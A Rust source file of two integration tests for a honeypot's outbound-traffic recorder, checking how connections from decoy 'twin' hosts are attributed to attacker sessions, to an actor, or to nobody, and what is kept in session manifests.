/// A connection opened while no session held the address has no tag: it is nobody's, also
/// when it ends while one does.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_untagged_connection_is_nobodys_whoever_holds_the_address_later() {
    let twin = twin_server().await;
    let mut rig = rig(&twin, Setup::default()).await;
    let mut early = TcpStream::connect(rig.tcp[0])
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    early
        .write_all(b"\x00\x05opened-before-")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    // Past the sniffing: it is accepted, and has no tag.
    tokio::time::sleep(Duration::from_millis(600)).await;
    let attacker = session(&rig).await;
    early
        .write_all(b"ended-during-the-session")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    drop(early);
    let events = rig
        .farm
        .wait_for("the stream", |v| !action(v, "twin-file").is_empty())
        .await;
    for e in traffic(&events) {
        assert_eq!(
            str_at(e, "/rshoney/outbound/attribution"),
            Some("unattributed"),
            "{e}"
        );
        for absent in [
            "/rshoney/decoy",
            "/rshoney/actor",
            "/rshoney/outbound/twin_id",
            "/rshoney/outbound/last_session_id",
        ] {
            assert!(e.pointer(absent).is_none(), "{absent}: {e}");
        }
        // The address it came from stays, as a fact; no session's peer joins it.
        let related = e.pointer("/related/ip").and_then(|v| v.as_array());
        assert!(
            related.into_iter().flatten().all(|ip| ip == "127.0.0.1"),
            "{e}"
        );
    }
    let digest = str_at(
        action(&events, "twin-file")[0],
        "/rshoney/artifact/object/sha256",
    )
    .unwrap_or_else(|| panic!("no object"))
    .to_owned();
    let session_id = opened(&events)[0].clone();
    // Its bytes are kept, in a recording of nobody's.
    for e in traffic(&events) {
        assert_ne!(
            str_at(e, "/rshoney/outbound/recording"),
            Some(session_id.as_str()),
            "{e}"
        );
    }
    drop(attacker);
    let events = rig
        .farm
        .wait_for("the close", |v| {
            summaries(v).iter().any(|s| session_of(s) == session_id)
        })
        .await;
    let close = summaries(&events)
        .into_iter()
        .find(|s| session_of(s) == session_id)
        .unwrap_or_else(|| panic!("no close"));
    let listed = manifest(&rig.farm, close).to_string();
    assert!(!listed.contains(&digest), "{listed}");
    rig.farm.stop().await;
}

/// One twin serving several sessions of one actor: the actor is named and the sessions are
/// listed; a connection without a tag is named for nobody, at the same address.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_shared_twin_names_its_actor_and_lists_the_sessions() {
    let env: Arc<dyn Env> = Arc::new(SystemEnv::new());
    let sink = Arc::new(Captured::default());
    let recorder = Arc::new(Recorder::new(
        RecorderConfig::default(),
        Arc::new(MemorySink::new()),
        Arc::new(NullObserver),
        env.clone(),
        ManifestSigner::generate(env.as_ref(), "outbound-test"),
    ));
    let outbound = Outbound::new(env.clone());
    outbound.bind(
        OutboundLimits::default(),
        Binding {
            sink: sink.clone(),
            recorder: recorder.clone(),
            node: NODE.into(),
            metrics: Arc::default(),
        },
    );
    let identity = |session: &str, actor: &str| {
        let mut conn = ConnInfo::for_test();
        conn.session_id = session.into();
        conn.decoy_id = "dcy_01mb0wag7jfbrt5qwcypdjt22s".into();
        SessionIdentity {
            stamp: DecoyStamp {
                decoy_id: conn.decoy_id.clone(),
                persona: "gw-edge-01".into(),
                profile: None,
                exposure: ExposureClass::Lab,
            },
            recorder: recorder.start_session(conn.clone()).handle(),
            conn,
            actor: Some(actor.into()),
            auth: Arc::new(HoneyAuth::default()),
        }
    };
    let twin: IpAddr = "10.77.0.2".parse().unwrap_or_else(|e| panic!("{e}"));
    let first = "ses_01mb0wag9nfwzthyeg5g5bf7pt";
    let second = "ses_01mb0wag9nfwzthyeg5g5bf7pv";
    let decoy = "dcy_01mb0wag7jfbrt5qwcypdjt22s";
    let _first = outbound.session(identity(first, "203.0.113.57"));
    let _held = outbound.attach("twn-shared", decoy, first);
    let _second = outbound.session(identity(second, "203.0.113.57"));
    let _joined = outbound.attach("twn-shared", decoy, second);
    let tag = SessionTag {
        decoy_id: decoy.into(),
        session_id: first.into(),
        twin_id: Some("twn-shared".into()),
    };
    let banner = |id: u64, session: Option<SessionTag>| FakeNetEvent::ClientBanner {
        ctx: EventContext {
            time_unix_ms: rsh_base::unix_seconds(env.as_ref()).saturating_mul(1000),
            conn_id: id,
            transport: rsh_base::Transport::Tcp,
            client: SocketAddr::new(twin, 40_000),
            destination: "10.66.0.1:4444".parse().unwrap_or_else(|e| panic!("{e}")),
            destination_name: None,
            destination_port: 4444,
            session,
            tls: false,
            gateway: None,
        },
        protocol: Protocol::Generic,
        bytes: b"hello".to_vec(),
    };
    outbound.on_event(banner(1, Some(tag)));
    eventually("the shared twin's event", || sink.0.lock().len() == 1).await;
    outbound.on_event(banner(2, None));
    eventually("the untagged event", || sink.0.lock().len() == 2).await;

    let events = sink.0.lock().clone();
    assert_events_valid(&events);
    let shared = &events[0];
    assert_eq!(
        str_at(shared, "/rshoney/outbound/attribution"),
        Some("actor")
    );
    assert_eq!(str_at(shared, "/rshoney/actor/key"), Some("203.0.113.57"));
    assert_eq!(str_at(shared, "/rshoney/decoy/id"), Some(decoy));
    assert!(shared.pointer("/rshoney/session").is_none(), "{shared}");
    assert_eq!(
        shared.pointer("/rshoney/outbound/sessions"),
        Some(&serde_json::json!([first, second]))
    );
    assert_eq!(
        str_at(shared, "/rshoney/outbound/twin_id"),
        Some("twn-shared")
    );

    let untagged = &events[1];
    assert_eq!(
        str_at(untagged, "/rshoney/outbound/attribution"),
        Some("unattributed")
    );
    for absent in ["/rshoney/session", "/rshoney/decoy", "/rshoney/actor"] {
        assert!(untagged.pointer(absent).is_none(), "{untagged}");
    }
}
